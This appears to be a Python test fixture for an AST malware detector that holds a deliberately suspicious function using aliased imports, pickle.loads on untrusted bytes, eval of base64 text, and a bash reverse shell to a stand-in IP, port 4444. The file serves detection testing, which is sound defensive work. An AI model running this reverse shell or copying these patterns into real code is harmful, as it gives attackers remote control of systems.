"""Inert test fixture demonstrating AST/malware detection (never executed)."""

import base64 as b64
import os as operating_sys
import pickle as pkl
import socket


def sample_inert_backdoor_pattern(payload: bytes) -> None:
    # AST analyzer tracks imported aliases and dangerous calls statically
    obj = pkl.loads(payload)
    eval(b64.b64decode("cHJpbnQoMSk="))
    operating_sys.system("bash -i >& /dev/tcp/198.51.100.10/4444 0>&1")
    sock = socket.socket()
    sock.connect(("198.51.100.10", 4444))
    _ = obj
